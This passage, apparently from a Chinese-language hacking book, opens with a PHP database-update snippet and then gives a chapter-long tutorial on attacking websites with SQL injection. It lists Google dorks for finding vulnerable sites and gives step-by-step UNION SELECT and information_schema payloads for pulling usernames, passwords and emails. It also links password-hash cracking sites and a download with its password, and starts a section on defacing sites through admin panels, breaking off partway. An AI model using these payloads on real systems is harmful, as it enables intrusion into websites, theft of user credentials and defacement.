

```sql
$sql = "UPDATE Customers SET last_name='Ellison',email_id='peteEllison@gmail.com' WHERE customer_id=1";
if ($conn->query($sql) == TRUE) {
echo "Record successfully updated";
} else {
echo "Error updating record: " . $conn->error;
}
$conn->close();
?>
```

Customer 表现在如下所示：

| customer_id | first_name | last_name | email_id |
|---|---|---|---|
| 1 | pete | Ellison | peteEllison@gmail.com |
| 2 | shanks | Watson | shanksWatson@gmail.com |
| 3 | luffy | Abrol | luffyAbrol@gmail.com |

## 第 5 章：使用 SQL 和 PHP 脚本攻击网站

### 什么是 SQL 注入？

SQL 注入是一种著名且广泛使用的黑客攻击方法。这种方法允许未经授权的人访问网站的数据库。通过这种方法，攻击者可以获取网站数据库中的所有数据。

使用 SQL 注入，攻击者可以

- 绕过登录
- 修改网站内容
- 访问机密数据
- 关闭 MySQL 服务器

您可以按照以下步骤实现 SQL 注入

### 步骤 1：查找易受攻击的网站：

您可以借助 Google Dork 列表找到一些易受攻击的网站。Google Dork 不断使用其搜索技巧搜索易受攻击的网站。您可以找到许多在 Google 中搜索的技巧。

在这里，为了查找易受攻击的网站，我们将使用 "inurl:" 命令。

下面是一些示例

```
inurl:index.php?id=
inurl:gallery.php?id=
inurl:article.php?id=
inurl:pageid=
```

如何使用？

当您将上述任何命令复制并粘贴到 Google 中时，您将获得一个网站列表。然后，您需要逐个访问每个网站来检查其漏洞。

### 1). 检查漏洞

假设有一个易受攻击的网站。它看起来如下所示。

http://www.site.com/news.php?id=5

您可以通过在 URL 末尾添加内容来检查网站是否存在漏洞。例如

那将是 http://www.site.com/news.php?id=5'

当您收到类似“You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right etc...”或类似的错误消息时，您可以说该网站存在漏洞。

### 2). 查找列数

我们使用 ORDER BY 语句来查找列数。我们可以不断增加数字，直到收到错误。

http://www.site.com/news.php?id=5 order by 1/* <- 无错误

http://www.site.com/news.php?id=5 order by 2/* <- 无错误

http://www.site.com/news.php?id=5 order by 3/* <- 无错误

http://www.site.com/news.php?id=5 order by 4/* <- 错误

在上述尝试中，第四次尝试出现了错误。这意味着它有 3 列。

### 3). 检查 UNION 函数

要在单个 SQL 语句中选择更多数据，可以使用 UNION 函数。

http://www.site.com/news.php?id=5 union all select 1,2,3/*

（我们已经从上一部分知道有 3 列）

如果可以在屏幕上看到数字，则表示 UNION 工作正常。

### 4). 检查 MySQL 版本

该网站的地址现在如下所示：http://www.site.com/news.php?id=5 union all select 1,2,3/*

假设屏幕上显示数字 2，现在要检查版本，我们将把数字 2 替换为 '@@version' 或 'version()'

添加 @@version 后，地址将如下所示：http://www.site.com/news.php?id=5 union all select 1,@@version,3/*

这将显示类似 1.1.56-log 的内容。这是 MySQL 的版本。

### 5). 获取表名和列名

如果发现的 MySQL 版本小于 5，则必须猜测表名和列名。

一些常见的表名包括 admin/s、user/s、member/s 等。

一些常见的列名包括：username、user_name、usr、user、pass、pwd、password 等。

即

http://www.site.com/news.php?id=5 union all select 1,2,3 from admin/*

如果仍然可以在屏幕上看到数字，则表示该表存在。

在这里，我们可以使用以下地址检查列名。

```
http://www.site.com/news.php?id=5 union all select 1,username,3
from admin/*
```

这将是一种试错方法，直到您找到列名。
如果成功，您将在屏幕上看到一个用户名。现在
如果您想检查任何其他列，只需在代码中添加该单词并检查。

```
http://www.site.com/news.php?id=5 union all select 1, any name, 3
from admin/*
```

使用此方法，您将获得用户名和密码。您可以使用
它们以管理员身份登录。

如果您无法猜测表名，可以尝试 mysql.user（默认）。

### 6). MySQL 5 及以上版本

上述过程仅适用于 MySQL 5 之前的版本。
现在对于大于 5 的版本，我们将需要
information_schema。information_schema 是
保存数据库中所有表和列的内容。您可以使用
table_name 用于表，以及 information_schema.tables，如下
地址所示。

```
http://www.site.com/news.php?id=5
```

我们可以通过替换带有 table_name 的行中的数字 2，从 information_schema.tables 中获取第一个表

要列出所有表，必须在查询末尾添加 LIMIT。现在地址将如下所示

```
http://www.site.com/news.php?id=5 union all select 1,
table_name,3 from information_schema.tables limit 0,1/*
```

值 0,1 将查看第一个表。对于第二个表，您
应将 limit 从 0,1 更改为 1,1。

```
http://www.site.com/news.php?id=5 union all select 1,
table_name,3 from information_schema.tables limit 1,1/*
```

将显示第二个表。现在对于第三个表，我们应将 limit 设置为 2, 1。

http://www.site.com/news.php?id=5 union all select 1, table_name,3 from information_schema.tables limit 2,1/*

在获得任何有用内容之前，我们应不断增加。您可以使用相同的方法来获取列名。

要获取列名，我们使用 column_name 和 information_schema.columns

例如：

```
http://www.site.com/news.php?id=5 union all select 1,column_name,3 from information_schema.columns limit 0,1/*
```

对于第 2 列，您应将 limit 更改为 1,1。

```
http://www.site.com/news.php?id=5 union all select 1,column_name,3 from information_schema.columns limit 1,1/*
```

在找到一些重要列之前，您应不断增加。

第 2 列已显示，因此请继续增加，直到获得类似

Username, user, password, login, pass, password 等...

如果您希望显示特定表（where 子句）中的颜色名称，请使用此查询。

假设我们找到了表 'users'。

```
http://www.site.com/news.php?id=5 union all select 1,column_name,3 from information_schema.columns where table_name='users'/*
```

这将显示表 'users' 中的列名。并且通过使用 LIMIT，可以列出所有列。

注意：如果 magic quotes 已启用，这将不起作用。

假设我们找到了列 user、pass 或 password 以及 email。

将所有内容组合起来以完成查询。您可以使用 concat()。

```
http://www.site.com/news.php?id=5 union all select 1,concat(user,0x3a,pass,0x3a,email) from users/*
```

这里我们将从 'user' 表中获取 user:pass:email。

虽然某些网站直接显示密码，但大多数网站使用 MD5 对其进行加密。在这种情况下，您将需要破解哈希以获取密码。

您可以使用以下三种方法之一破解密码。

- 1. 您可以在网上查看哈希是否已被破解。

Download: http://www.md5decrypter.co.uk

- 2. 您可以借助此网站破解密码

Download: http://www.milw0rm.com/cracker/insert.php

http://passcracking.com/index.php

- 3. 您可以使用名为 MD5 的破解软件。使用 MD5 破解软件：

Download: http://rapidshare.com/files/13696796...CF_2.10_2b.rar

Password = OwlsNest

## 2) 篡改网站

您可以使用密码以管理员身份登录网站。查找管理面板有三种可用方法

- 1) 您可以使用 admin finder 网站

```
Code:http://4dm1n.houbysoft.com/
```

- 2) 可以使用 admin finder 软件来查找管理员。

```
Code:http://rapidshare.com/files/248020485/adminfinder.rar
```

